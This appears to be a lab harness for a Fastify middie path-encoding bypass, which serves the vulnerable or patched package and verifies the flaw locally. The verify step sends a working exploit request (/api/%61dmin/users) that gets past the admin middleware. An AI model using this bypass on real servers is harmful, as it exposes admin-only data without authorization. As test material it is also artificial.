// Reference lab on the REAL packages: fastify 5.12.8 + @fastify/middie.
// Admin authorization is path-scoped middleware (app.use('/api/admin', ...)); authentication is
// a correct global hook. Vulnerable: @fastify/middie 9.0.3, whose middleware matcher compares
// the raw URL, so /api/%61dmin/users skips the admin check while Fastify's router decodes it
// and serves /api/admin/users (GHSA-cxrg-g7r8-w69p, CVE-2026-22031). Patched: 9.1.0.
import { client } from './_kit.mjs';

export const meta = { playbook: 'middleware-path-encoding-bypass' };
const USERS = new Map([['token-casey', { name: 'casey', admin: false }]]);
const DIRECTORY = [
  { name: 'casey', role: 'member' },
  { name: 'root-ops', role: 'admin', recovery_codes: 'ADMIN-DIRECTORY-MARKER-7f3a' },
];

export async function start({ patched }) {
  const { default: Fastify } = await import('fastify');
  const { default: middie } = await import(patched ? 'fastify-middie-9.1.0' : 'fastify-middie-9.0.3');
  const app = Fastify();
  // authentication: a global hook (correct)
  app.addHook('onRequest', async (request, reply) => {
    if (request.url === '/api' || request.url === '/api/') return;
    const user = USERS.get(/^Bearer (.+)$/.exec(request.headers.authorization ?? '')?.[1] ?? '');
    if (!user) return reply.code(401).send({ error: 'login required' });
    request.raw.user = user;
  });
  await app.register(middie);
  // authorization: path-scoped middleware on the admin prefix (the part the encoding skips)
  app.use('/api/admin', (req, res, next) => {
    if (req.user?.admin) return next();
    res.statusCode = 403;
    res.setHeader('content-type', 'application/json; charset=utf-8');
    res.end(JSON.stringify({ error: 'admin role required' }));
  });
  app.get('/api', async () => ({ routes: ['GET /api/me', 'GET /api/admin/users  (admins only)', 'GET /api/admin/audit  (admins only)'] }));
  app.get('/api/me', async (request) => ({ name: request.raw.user.name, admin: request.raw.user.admin }));
  app.get('/api/admin/users', async () => ({ users: DIRECTORY }));
  app.get('/api/admin/audit', async () => ({ events: [] }));
  await app.listen({ port: 0, host: '127.0.0.1' });
  return { url: `http://127.0.0.1:${app.server.address().port}`, close: () => app.close() };
}

export async function verify(base) {
  const http = client(base);
  const token = 'token-casey';
  await http('GET', '/api');
  const me = await http('GET', '/api/me', { token });
  const nf = await http('GET', '/api/no-such-route-404', { token });
  // the middleware tell: a route that does not exist under the prefix is refused, not 404
  const ghost = await http('GET', '/api/admin/no-such-route-404', { token });
  const ctl = await http('GET', '/api/admin/users', { token });
  const hit = await http('GET', '/api/%61dmin/users', { token });
  return {
    control: me.json?.admin === false && nf.status === 404 && ghost.status === 403 && ctl.status === 403,
    controlEvidence: `/api/me admin=${me.json?.admin}, unknown route ${nf.status}, unknown admin route ${ghost.status}, /api/admin/users ${ctl.status}`,
    ok: hit.status === 200 && hit.text.includes('ADMIN-DIRECTORY-MARKER'),
    evidence: `/api/%61dmin/users → ${hit.status}${hit.json?.error ? ` ${hit.json.error}` : ''}`,
    steps: ['prefix-refusal', 'map-protected-routes', 'path-variants', 'verify'],
  };
}
